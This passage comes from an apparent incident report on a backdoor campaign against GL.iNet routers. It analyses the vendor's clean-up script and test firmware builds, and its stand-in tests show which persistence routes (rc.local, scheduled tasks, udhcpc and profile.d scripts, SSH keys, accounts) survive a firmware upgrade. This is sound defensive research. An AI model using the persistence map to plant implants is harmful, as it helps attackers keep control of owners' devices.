  is the start-up file the older backdoor changes.
- Only if `/etc/config/.gl` exists, it removes that folder, one line in `/etc/rc.local` that runs
  a `boot.sh` from it, and scheduled-task lines that run `watch.sh`, `wake.sh` and `rtty_keep.sh`
  from `/etc/glinet/.cache`.
- It does not remove `/bin/ulogd`, `/usr/bin/monitord`, the keep-list line or
  `/etc/glinet/.cache` itself. Restoring the start-up script removes the lines that start the
  backdoor at boot; we have not tested what still runs after the update.

*Updated 25 November 2026.* We tested it on 23 November (finding R-24, and the README under
[Fixed firmware](../README.md#fixed-firmware)). And this is the script of the builds of 22 and
23 November. The two builds of 24 November that we read carry a new one of 76 lines: it also ends the `monitord`
and `ujaild` processes, deletes `/bin/ulogd`, `/usr/bin/monitord` and `/usr/sbin/ujaild`, restores
the keep-list file, and removes `/etc/config/.gl`, `/etc/glinet/.cache` and `/etc/gl_nas/.cache`
without the condition (finding R-40; not tested on a device). *Added 30 November 2026:* of the four
second-stage names it names only `ujaild` ([loader page, section 14](older-backdoor-loader.md#14-observed-live-30-november-2026)).

**The same script in every build (finding R-23).** On 23 November we took the fixed build of
each of the eighteen models from the mirror, each matching its published SHA-256, and unpacked
seventeen (the GL-E5800 file is in a format we could not open).

- All seventeen carry `gl-sdk4-system-check` 1.0-1 with one file, the script above, byte for
  byte the same: SHA-256 `1632adc736f1f84c0df3fb84846dbf10c05908ee5ceb41b273176cb4d1fbf6c5`.
- A plain-text search of every unpacked file for `ulogd`, `monitord`, `ujaild`, `adguardns` and
  `config/.gl` finds the last only in that script and the others nowhere. So the script is the
  whole clean-up. The search would not see a name held inside compressed data.
- The cloud package build differs by model: git-2026.323 (GL-MT3000, GL-MT6000, GL-MG1300),
  git-2026.325 (GL-BE10000, GL-BE14000, GL-BE3600, GL-BE6500, GL-BE9300, GL-MT3600BE,
  GL-MT5000, GL-SFT1200, GL-X2000) and git-2026.326 (GL-AX1800, GL-AXT1800, GL-MT2500,
  GL-X3000, GL-XE3000).
- In GL-MT3000 4.11.1 the script runs at boot step 10, before the scheduled-task service (50)
  and before the start-up script it restores (99).
- The handler fix above was read in the GL-MT3000 build only. We have not read it in the other
  sixteen.

**What an upgrade with settings kept leaves behind (finding R-24).** GL.iNet's notice of
23 November says the security firmware removes the malware and that settings can be kept. We
tested that on a GL-MT3000 with harmless stand-ins: files of our own that only write a log line
when they run, placed where the known persistence sits and in other places that an upgrade
keeps. Controls: before placing them, none present; after a restart on 4.11.0, every one that
can run had run. Then the upgrade to 4.11.1, settings kept.

| Placed before the upgrade | After the upgrade | Ran on 4.11.1 |
|---|---|---|
| The changed start-up file of the older backdoor | Put back to the firmware's own | No |
| `/bin/ulogd`, with the backdoor's own line in the upgrade keep list | Still there | No |
| `/usr/bin/monitord` | Gone: an upgrade does not carry it | No |
| `/etc/config/.gl` with a `boot.sh`, its `rc.local` line, three scheduled-task lines | Removed by the script | No |
| `/etc/glinet/.cache`, a replaced `netstat` | Gone: an upgrade does not carry them | No |
| An added SSH key; an added account | Still there | (these do not run) |
| A different line in `rc.local` | Still there | Yes, at boot |
| A different scheduled-task line | Still there | Yes |
| A script in `/etc/udhcpc.user.d` | Still there | Yes, at boot |
| A script in `/etc/profile.d` | Still there | Not triggered in the test |

- The script does what it says: the start-up routes it names are removed before they run.
- `/bin/ulogd` survives only because the backdoor adds it to the keep list. A file placed in
  `/bin` without that line is dropped by any upgrade. After the upgrade the keep-list line
  itself is gone, because the keep list is the new firmware's.
- Everything the script does not name is carried over with the settings. The keep list in
  4.11.1 is not narrowed: all of `/etc/config`, the scheduled-task tables, `/etc/rc.local`,
  the SSH server's authorised keys, the account and password files, `/etc/udhcpc.user.d` and
  `/etc/profile.d`.
- On 4.11.0 the firmware itself ran the replaced `netstat` 133 times in five minutes, so a
  replaced `netstat` does not wait for the owner to type the command.
- Limits: one router, one model, upgraded with the router's command-line upgrade tool (the web
  interface runs the same tool; which options it passes was not read). The stand-ins copy file
  names and start-up routes, not the real programs. A real implant that is running during the
  upgrade is not covered.

**What a reinstall replaces (finding R-25).** Read on the same GL-MT3000: the upgrade removes
and recreates the kernel, the firmware image and the writable layer. It does not write the boot
loader partitions or the partition that holds the device's own data (serial number, hardware
address, DDNS id, country code); a factory reset clears only the writable layer. No
before-and-after comparison of those partitions was made.

*Corrected 27 November 2026.* Two points above have been measured since, on a GL-MT3000 of our
own (findings R-45 and R-46). A factory reset does not clear the whole writable layer: it removes
what is visible there and keeps every hidden folder with its files. And the comparison has been
made: the boot loader partitions, the boot loader's settings and the partition with the device's
own data had the same checksums before and after an upgrade with settings kept, a factory reset
and an upgrade without settings.

**KVMs.** The same test on an RM1, upgraded from 1.10.2 to 1.10.3 through its web interface with
the configuration kept: a boot script and an added SSH key both survived, and the script ran at
the first boot (finding K-12, [kvm-firmware.md](kvm-firmware.md)).

### The check was in test builds before the attack

*Added 24 December 2026* (finding R-69). These are the test builds we have read from the eight weeks
before the attack, with the first fixed stable build of the GL-MT3000 for comparison. "Seen" is when our
[firmware mirror](https://gl-fw.remotetohome.io/) first found the build on GL.iNet's list, in UTC; it
looks a few times a day, so a build can have been listed some hours earlier. The attack of
20 November falls between the last two rows.

| Build | Seen (2026) | `gl-sdk4-cloud` build | Checker file | `virtual_ip_info` | SHA-256 begins |
|---|---|---|---|---|---|
| [GL-MT3000 4.11.1 beta1](https://gl-fw.remotetohome.io/firmware/mt3000/testing/mt3000-4.11.1_beta1-1148-0929-1790679957.tar) | 29 Sept 12:17 | git-2026.240.26473-4c68d9a | not there | **no check** | `caf8d1f1a73f71e7` |
| [GL-BE14000 4.11.0 beta4](https://gl-fw.remotetohome.io/firmware/be14000/testing/be14000-4.11.0_beta4-1109-1012-1791810146.bin) | 13 Oct 18:15 | 26.240.26473~4c68d9a | not there | **no check** | `85c68e4559348abb` |
| [GL-BE14000 4.11.0 beta5](https://gl-fw.remotetohome.io/firmware/be14000/testing/be14000-4.11.0_beta5-1114-1023-1792756895.bin) | 24 Oct 12:15 | 26.289.35918~856af2b | called, but not there | refuses every message | `c74f734022997aa7` |
| [GL-BE14000 4.11.0 beta6](https://gl-fw.remotetohome.io/firmware/be14000/testing/be14000-4.11.0_beta6-1118-1029-1793240152.bin) | 29 Oct 06:17 | 26.300.06576~f83b61b | there | checks the input | `2f5cbc56d2f6e0d5` |
| [GL-MT3000 4.11.1 beta2](https://gl-fw.remotetohome.io/firmware/mt3000/testing/mt3000-4.11.1_beta2-1149-1106-1793956271.tar) | 6 Nov 13:20 | git-2026.240.26473-4c68d9a | not there | **no check** | `4719d3072b24d717` |
| [GL-MT3600BE 4.11.0 beta1](https://gl-fw.remotetohome.io/firmware/mt3600be/testing/mt3600be-4.11.0_beta1-1201-1111-1794390389.bin) | 11 Nov 13:21 | 26.307.27661~efef880 | there | checks the input | `ccfd605f7b279182` |
| [GL-AXT1800 4.8.4 beta2](https://gl-fw.remotetohome.io/firmware/axt1800/testing/axt1800-4.8.4_beta2-974-1111-1794400198.tar) | 12 Nov 07:23 | git-2026.079.37477-54c8134 | not called | **no check** | `e1d7010b6fe0a55b` |
| [GL-MT3600BE 4.11.0 beta2](https://gl-fw.remotetohome.io/firmware/mt3600be/testing/mt3600be-4.11.0_beta2-1204-1113-1794568402.bin) | 16 Nov 01:20 | 26.307.27661~efef880 | there | checks the input | `f7fe329a7d0fb786` |
| [GL-MT3000 4.11.1, stable](https://gl-fw.remotetohome.io/firmware/mt3000/release/mt3000-4.11.1_release3-1221-1122-1795355349.tar) | 22 Nov 16:33 | git-2026.323.29141-d7574f9 | there | checks the input | `d511cc5c9158af69` |

- **The check is the same one as in the fixed firmware.** The handler has the same 394 instructions in
  GL-BE14000 beta5 and beta6 and in both GL-MT3600BE builds. Against the stable GL-MT3000 4.11.1 only
  internal slot numbers differ. The checker, where it is there, has the same instructions as in 4.11.1.
- **Beta5 has half of it.** Its AstroWarp module asks for `mpifd.parameter_validator`, and no file of
  that name is anywhere in the image. The handler then logs "no parameter_validator ~" and returns
  before it builds any command. So the attacked command does nothing there, good message or bad.
- **The builds without it are the old code.** In GL-MT3000 4.11.1 beta1 and beta2 the AstroWarp module
  is the same file as in the stable 4.11.0. In GL-BE14000 beta4 the handler has the same 375
  instructions.
- **GL.iNet's own dates are earlier still.** The package build numbers read as a year and a day of the
  year. The cloud package in beta5 is 26.289, which is 16 October; so is the package that holds the
  checker in beta6 (`gl-sdk4-mpifd` 26.289.35441). Those stamps are GL.iNet's; the "Seen" dates are
  ours.
- **A stable release after that date still had the flaw, by GL.iNet's own report.** It lists GL-E5800
  4.10.2 as affected; our mirror first saw that release on the stable list on 16 November. We have not
  read that build.
- **None of the eight test builds in the table carries the clean-up script** of the security firmware.
  Do not use one to clean a router that was hit.

What this does not show:

- **Why the check was added,** or whether GL.iNet knew then that the flaw could be abused. A check like
  this is also ordinary hardening. GL.iNet's timeline says that on 20 November at 03:55 UTC it
  identified the routes by which commands could reach devices, the AstroWarp component among them.
  Neither the timeline, nor its report on this flaw, nor its advisories page mentions a check in
  earlier test builds (read on 24 December).
- **That these are the first builds with it.** They are the ones we have read. Our mirror lists other
  test builds of October and November that we have not opened, among them GL-BE10000 4.11.0 beta1 of
  12 October and the nightly builds of several models.
- **How a device behaves.** This is a reading of the compiled programs. We have not sent the message to
  a router running any of these builds.

## What is still open

1. **One further weakness in the cloud client.** It is separate from the handler and not
   addressed in GL-MT3000 4.11.1: the component involved is byte for byte the same as in 4.11.0
   (finding R-21). It was reported to GL.iNet on 22 November 2026 and is not described here
   until it is fixed.
2. **How the older backdoor was installed.**
3. **What changed in `/etc/config/wireguard_server`** 9 to 12 seconds after each backdoor install.
   Only a copy of the file from before, or GL.iNet's records, can show it. *30 November 2026:* on
   three routers for which we hold a backup from before the install, nothing changed
   ([The older backdoor](#the-older-backdoor)); what makes the write is still not known.
4. **Whether devices with the cloud service on but not bound to an account were reachable.**
5. **Whether the fixed firmware of every model carries the same handler fix.** We have read it
   in one. The clean-up script is the same in the seventeen builds we unpacked; the GL-E5800
   build is unread. (*25 November 2026:* that is the first round's script; the second round's is
   finding R-40, read in two builds.)
6. **Who sent the message that tried to end the shells**, and whether routers that reported the
   implant folders were sent anything further. (*25 November 2026:* see the update under that
   message above.)

## Method and limits

The routers are ones we manage or own: 199 reached by 22 November, 166 of them showing the attack
of 20 November, the older backdoor, or both ([field survey](field-survey.md)). That is not a
random sample: almost all have GoodCloud switched on, and only routers that were online when we
checked are counted.

Measured on the routers, read-only before any change: the process list and connections, process
start times from `/proc`, the pipe, the firewall rule, the state file and its two times, the
start-up script and keep list compared with the copies under `/rom`, the cloud binding time,
the cloud package version, the WAN address, and on some routers the memory of the cloud client,
the shells and the backdoor processes. Read from firmware: the cloud client's module files from
GL.iNet's release images, each matching its published SHA-256, and from three routers (on the
4.8.3 router the files matched the image).

Limits, in one place:

- The 4.7 builds of the handler were confirmed by strings only.
- Package build git-2025.062, in GL-AXT1800 and GL-AX1800 4.7.0, has not been read.
- When the cloud side became usable by an outsider is not known.
- From the routers we cannot see what the attacker's server did with the answers, or what else
  was sent to routers that restarted before we checked.
- A router restarted since 20 November keeps only the state file and the older backdoor; a clean
  result on it says little.
- File dates on the older backdoor are the routers' own clocks; only 40 of the 49 gave a real date.
  *Corrected 25 November 2026: that is by the files' change time. By modification time all 49
  give a date (the correction of 24 November above, and finding R-18).*
- The fix was read in GL-MT3000 4.11.1 only, and not tested against the attack message.
- The cloud log entry is Reported, not checked by us. *Updated 25 November 2026: checked by us in
  our own GoodCloud account on 24 November (finding R-37).*
